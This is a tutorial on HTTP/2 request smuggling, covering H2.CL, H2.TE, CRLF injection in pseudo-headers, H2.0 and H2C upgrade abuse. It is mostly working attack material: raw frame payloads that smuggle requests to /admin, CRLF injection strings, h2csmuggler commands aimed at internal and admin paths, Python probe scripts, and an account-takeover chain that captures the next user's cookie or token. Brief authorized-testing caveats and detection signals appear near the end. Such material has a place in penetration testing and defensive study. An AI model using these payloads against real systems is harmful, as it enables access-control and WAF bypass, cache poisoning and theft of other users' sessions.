# HTTP/2 Smuggling Techniques Explained

> HTTP/2's binary framing protocol introduces a new smuggling attack surface, especially in HTTP/2 → HTTP/1.1 downgrade-proxy scenarios.

---

## 1. HTTP/2 smuggling attack surface overview

```
HTTP/2 smuggling types:
├─ H2.CL — HTTP/2 frontend → HTTP/1.1 backend, inject Content-Length
├─ H2.TE — HTTP/2 frontend → HTTP/1.1 backend, inject Transfer-Encoding
├─ H2.0  — HTTP/2 exclusive smuggling (pure H2 internal smuggling)
├─ CRLF in pseudo-headers — abuse HTTP/2 pseudo-header injection of newline characters
└─ H2C smuggling — HTTP/2 cleartext upgrade abuse (bypass reverse proxy)
```

---

## 2. H2.CL attack (HTTP/2 → HTTP/1.1 downgrade + Content-Length injection)

### 2.1 Mechanism

```
HTTP/2 uses frame length (DATA frame length) to determine request body size; no Content-Length header is needed.
But when the frontend proxy downgrades to HTTP/1.1, it converts HTTP/2 headers into HTTP/1.1 headers.

If the frontend does not validate/does not sanitize a manually set content-length header in the HTTP/2 request:
├─ The attacker sets content-length: 0 in the HTTP/2 request
├─ But the actual DATA frame contains extra data
├─ The frontend reads all data according to frame length → forwards to the backend
├─ The backend reads only an empty body according to Content-Length: 0 → the remaining data becomes the prefix of the next request
└─ Smuggling succeeds
```

### 2.2 Attack payload

```
HTTP/2 request frames:
:method: POST
:path: /
:authority: target.com
content-length: 0

[DATA frame content]:
GET /admin HTTP/1.1\r\n
Host: target.com\r\n
\r\n
```

What the backend (HTTP/1.1) sees:
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 0

GET /admin HTTP/1.1
Host: target.com

```

The backend processes the first request according to CL=0, and `GET /admin` is treated as a separate second request.

### 2.3 Building it manually in Burp Suite

```
In Burp Repeater:
1. Ensure HTTP/2 is used (Inspector → Protocol → HTTP/2)
2. Manually add the content-length: 0 header (Burp allows setting it in HTTP/2)
3. Write the smuggled HTTP/1.1 request into the request body
4. Send and observe the response

⛔ Key point: some CDNs/proxies automatically remove content-length in HTTP/2
   → you need to test whether the target allows this header through
```

---

## 3. H2.TE attack

### 3.1 Mechanism

```
The HTTP/2 spec forbids the transfer-encoding header (HTTP/2 uses the framing mechanism instead of chunked transfer).
But some frontend proxies do not remove the transfer-encoding header when downgrading.

Attack path:
├─ The attacker injects transfer-encoding: chunked into the HTTP/2 request
├─ The frontend ignores the header (HTTP/2 does not use TE)
├─ After downgrading, the backend receives an HTTP/1.1 request with transfer-encoding: chunked
├─ The backend parses according to chunked → inconsistent with the actual Content-Length
└─ The smuggling window opens
```

### 3.2 Payload example

```
HTTP/2 request:
:method: POST
:path: /
:authority: target.com
content-length: 4
transfer-encoding: chunked

[DATA]:
0\r\n
\r\n
GET /admin HTTP/1.1\r\n
Host: target.com\r\n
\r\n
```

---

## 4. HTTP/2 pseudo-header CRLF injection

### 4.1 Mechanism

```
HTTP/2 headers are binary-encoded (HPACK), so in theory there is no CRLF problem.
But when downgrading to HTTP/1.1, header values are directly concatenated into the text format.

If the frontend does not filter CRLF in HTTP/2 header values:
├─ Inject \r\n into pseudo-headers (:path, :authority) or normal headers
├─ After downgrading, it becomes header injection in HTTP/1.1
├─ Arbitrary headers, or even a complete smuggled request, can be injected
└─ The attack power is enormous
```

### 4.2 Injection via :path

```
HTTP/2 request:
:method: GET
:path: / HTTP/1.1\r\nHost: target.com\r\n\r\nGET /admin HTTP/1.1\r\nHost: target.com\r\nX: x
:authority: target.com

After downgrading, the backend sees:
GET / HTTP/1.1
Host: target.com

GET /admin HTTP/1.1
Host: target.com
X: x HTTP/1.1
Host: target.com
```

### 4.3 Injection via a normal header

```
HTTP/2 request:
:method: POST
:path: /
:authority: target.com
foo: bar\r\nTransfer-Encoding: chunked

After downgrading:
POST / HTTP/1.1
Host: target.com
Foo: bar
Transfer-Encoding: chunked
```

### 4.4 Doing it in Burp Suite

```
Injecting CRLF in Burp Repeater:
1. Switch to HTTP/2
2. Edit the header value in Inspector → Headers
3. Use \r\n injection (Burp allows input in binary mode)
4. Or use Shift+Enter to insert a newline into the header value

⛔ Most modern proxies have fixed this issue, but legacy systems still exist
```

---

## 5. H2.0 — HTTP/2 Exclusive Smuggling

### 5.1 Mechanism

```
No HTTP/1.1 downgrade is involved; smuggling happens purely at the HTTP/2 layer.

Scenario: both frontend and backend use HTTP/2, but frame parsing implementations are inconsistent

Attack surface:
├─ DATA frame padding abuse
│   HTTP/2 DATA frames support padding, and different implementations calculate the padding length differently
├─ CONTINUATION frame abuse
│   After a HEADERS frame sets END_HEADERS=0, subsequent CONTINUATION frames are handled inconsistently
├─ Stream multiplexing abuse
│   Abuse stream priority and dependencies to cause processing-order differences
└─ PUSH_PROMISE injection
    If the proxy forwards PUSH_PROMISE frames → arbitrary pushed content can be injected
```

### 5.2 CONTINUATION Flood / Abuse

```python
#!/usr/bin/env python3
"""HTTP/2 CONTINUATION frame abuse detection script"""
import h2.connection
import h2.config
import h2.events
import socket, ssl

def test_continuation_abuse(host, port=443):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(['h2'])
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    sock = socket.create_connection((host, port))
    sock = ctx.wrap_socket(sock, server_hostname=host)

    config = h2.config.H2Configuration(client_side=True)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    # Send an incomplete HEADERS (END_HEADERS=0)
    # Then send multiple CONTINUATION frames
    # Observe differences in server behavior
    sid = conn.get_next_available_stream_id()
    headers = [
        (':method', 'GET'),
        (':path', '/'),
        (':authority', host),
        (':scheme', 'https'),
    ]
    # Send normally (for comparison)
    conn.send_headers(sid, headers, end_stream=True)
    sock.sendall(conn.data_to_send())

    data = sock.recv(65535)
    events = conn.receive_data(data)
    for event in events:
        if isinstance(event, h2.events.ResponseReceived):
            print(f"[+] Response headers: {dict(event.headers)}")
    sock.close()
```

---

## 6. H2C Smuggling (HTTP/2 Cleartext upgrade smuggling)

### 6.1 Mechanism

```
H2C (HTTP/2 Cleartext) allows upgrading to HTTP/2 via the HTTP/1.1 Upgrade header:

The client sends:
GET / HTTP/1.1
Host: target.com
Upgrade: h2c
HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA
Connection: Upgrade, HTTP2-Settings

If the reverse proxy (e.g. Nginx/HAProxy) does not understand the h2c upgrade:
├─ The proxy forwards the request to the backend (as-is)
├─ The backend supports h2c → upgrades to HTTP/2
├─ Subsequent communication goes directly over HTTP/2 → bypassing the proxy's HTTP/1.1-layer checks
├─ The proxy cannot see the content of the upgraded requests
└─ Internal paths forbidden by the proxy can be accessed (/admin, /internal)
```

### 6.2 The h2csmuggler tool

```bash
# Install
pip3 install h2
git clone https://github.com/BishopFox/h2csmuggler.git
cd h2csmuggler

# Basic probe — detect whether the target supports h2c upgrade
python3 h2csmuggler.py -x https://target.com/ --test

# Access internal paths via h2c smuggling
python3 h2csmuggler.py -x https://target.com/ -t /admin
python3 h2csmuggler.py -x https://target.com/ -t /internal/api/users
python3 h2csmuggler.py -x https://target.com/ -t /server-status

# Specify method and data
python3 h2csmuggler.py -x https://target.com/ -t /admin/delete -m POST \
  -d '{"user":"victim"}'

# Use custom headers
python3 h2csmuggler.py -x https://target.com/ -t /admin \
  -H "X-Forwarded-For: 127.0.0.1"

# Batch-test paths
python3 h2csmuggler.py -x https://target.com/ -w wordlist.txt
```
### 6.3 Common exploitable scenarios

```
H2C smuggling typical bypasses:
├─ Reverse proxy ACL bypass → access /admin, /internal, /metrics
├─ WAF bypass → h2c traffic does not pass through the WAF's HTTP/1.1 rule engine
├─ Authentication bypass → front-end auth is at the HTTP/1.1 layer; upgraded H2 requests bypass authentication
├─ SSRF → access internal services through the proxy
└─ Information disclosure → access internal endpoints such as /server-status, /debug, /env

⛔ Key conditions:
├─ The reverse proxy must forward the Upgrade: h2c header (without blocking/understanding it)
├─ The backend service must support h2c upgrade
└─ Common vulnerable proxies: certain Nginx configurations, AWS ALB (older versions), Envoy (specific configurations)
```

---

## 7. Detecting HTTP/2 smuggling

### 7.1 Timing-based Detection

```
Method: send probe requests and measure response-time differences

H2.CL detection:
├─ Normal request: response time T1
├─ Inject CL=0 + extra DATA: response time T2
├─ If T2 is significantly greater than T1 → the backend is waiting for data from the next request to arrive
└─ Timeout behavior indicates successful smuggling

H2C detection:
├─ Send an Upgrade: h2c request
├─ Response 101 Switching Protocols → the backend supports h2c
├─ Response 200/400 but the proxy did not intercept the Upgrade header → smuggling may be possible
└─ Automate with h2csmuggler --test
```

### 7.2 Differential Response Detection

```
Method: smuggle a request that will change the response to the next request

Steps:
1. Send the smuggling request: the prefix contains GET /404-unique-path
2. Immediately send a normal GET / request
3. If the normal request returns 404 → smuggling succeeded (the response was poisoned)

⛔ Note: this may affect other users; use only in authorized testing
```

### 7.3 Response Analysis

```python
#!/usr/bin/env python3
"""HTTP/2 smuggling detection — differential response analysis"""
import h2.connection
import h2.config
import h2.events
import socket, ssl, time

def detect_h2cl(host, port=443):
    """Detect H2.CL smuggling"""
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(['h2'])
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    # Test 1: baseline time for a normal request
    sock = socket.create_connection((host, port))
    sock = ctx.wrap_socket(sock, server_hostname=host)
    config = h2.config.H2Configuration(client_side=True)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, [
        (':method', 'POST'), (':path', '/'),
        (':authority', host), (':scheme', 'https'),
        ('content-length', '5'),
    ])
    conn.send_data(sid, b'x=123', end_stream=True)
    sock.sendall(conn.data_to_send())

    t1 = time.time()
    data = sock.recv(65535)
    baseline = time.time() - t1
    sock.close()

    # Test 2: H2.CL probe (CL=0 but sending data)
    sock2 = socket.create_connection((host, port))
    sock2 = ctx.wrap_socket(sock2, server_hostname=host)
    conn2 = h2.connection.H2Connection(config=config)
    conn2.initiate_connection()
    sock2.sendall(conn2.data_to_send())

    sid2 = conn2.get_next_available_stream_id()
    conn2.send_headers(sid2, [
        (':method', 'POST'), (':path', '/'),
        (':authority', host), (':scheme', 'https'),
        ('content-length', '0'),
    ])
    # Send extra data — if smuggled, the backend will wait for the next request to complete
    smuggled = b'GET /detect-h2cl-12345 HTTP/1.1\r\nHost: ' + host.encode() + b'\r\n\r\n'
    conn2.send_data(sid2, smuggled, end_stream=True)
    sock2.sendall(conn2.data_to_send())

    t2 = time.time()
    sock2.settimeout(10)
    try:
        data2 = sock2.recv(65535)
        probe_time = time.time() - t2
    except socket.timeout:
        probe_time = 10.0
    sock2.close()

    print(f"[*] Baseline: {baseline:.3f}s | Probe: {probe_time:.3f}s")
    if probe_time > baseline * 3:
        print("[!] H2.CL smuggling likely — significant timing difference")
    else:
        print("[-] No obvious H2.CL smuggling detected")
```

---

## 8. Tool quick reference

| Tool | Purpose | Command |
|------|------|------|
| h2csmuggler | H2C upgrade smuggling | `python3 h2csmuggler.py -x URL -t /admin` |
| smuggler.py | general smuggling detection | `python3 smuggler.py -u URL` |
| Burp HTTP Request Smuggler | auto-detect various smuggling types | Burp Extension → Scan |
| Burp Repeater (HTTP/2) | manually build H2 smuggling | Inspector → edit headers/body by hand |
| h2 (Python library) | custom HTTP/2 frame manipulation | `pip3 install h2` |
| nghttp2 | HTTP/2 debug client | `nghttp -v https://target/` |
| curl --http2 | quick HTTP/2 test | `curl --http2 -v https://target/` |

---

## 9. Real-world exploitation scenarios

### 9.1 CDN/WAF bypass

```
Scenario: the CDN receives requests over HTTP/2 → downgrades to HTTP/1.1 and forwards to the origin

Exploitation:
├─ H2.CL smuggling → bypass the CDN's WAF rules
│   The CDN inspects the first request (normal POST /) → allows it through
│   The smuggled request (GET /admin?cmd=...) reaches the origin directly
│
├─ H2C smuggling → if the CDN forwards the Upgrade header
│   Upgraded traffic bypasses all of the CDN's L7 inspection
│
└─ CRLF in :path → inject extra headers to bypass the CDN cache key
    The CDN cache is poisoned → other users receive the malicious response
```

### 9.2 Internal routing manipulation

```
Scenario: in a microservice architecture, the API Gateway uses HTTP/2 → backend services use HTTP/1.1

Exploitation:
├─ Smuggle requests to different backend services
├─ Modify the Host header → route to internal services
├─ Inject X-Forwarded-For: 127.0.0.1 → bypass IP restrictions
└─ Smuggle requests to /metrics, /health, /debug endpoints
```

### 9.3 Account-takeover chain

```
Full exploitation chain:
1. Detect that H2.CL smuggling exists
2. Smuggle a request to steal the next user's Cookie/Token
   → prefix injection: POST /log?stolen= → the next user's request is concatenated into the parameter
3. Use the stolen Token to log in to the victim's account
4. Or smuggle an XSS payload → the next user's response contains the malicious script
```

---

## 10. Evasion and caveats

```
⛔ HTTP/2 smuggling affects other users:
├─ The smuggled request prefix will be concatenated onto the next arbitrary user's request
├─ It may cause other users' requests to fail (500 errors)
├─ Extreme caution is required when testing in production
├─ Use a unique identifier to track your smuggled requests
└─ First confirm with the timing method → then perform actual exploitation

Defensive detection signals:
├─ Malformed HTTP/1.1 requests appear in backend logs
├─ Abnormal Content-Length or Transfer-Encoding headers
├─ HTTP/2 requests contain headers that are not allowed in HTTP/1.1
└─ A sudden spike in the CDN/proxy error rate
```

---

## Reference links

- [James Kettle - HTTP/2: The Sequel is Always Scarier (2021)](https://portswigger.net/research/http2)
- [BishopFox - h2csmuggler](https://github.com/BishopFox/h2csmuggler)
- [HTTP/2 RFC 9113](https://www.rfc-editor.org/rfc/rfc9113)
- [PortSwigger - HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling)
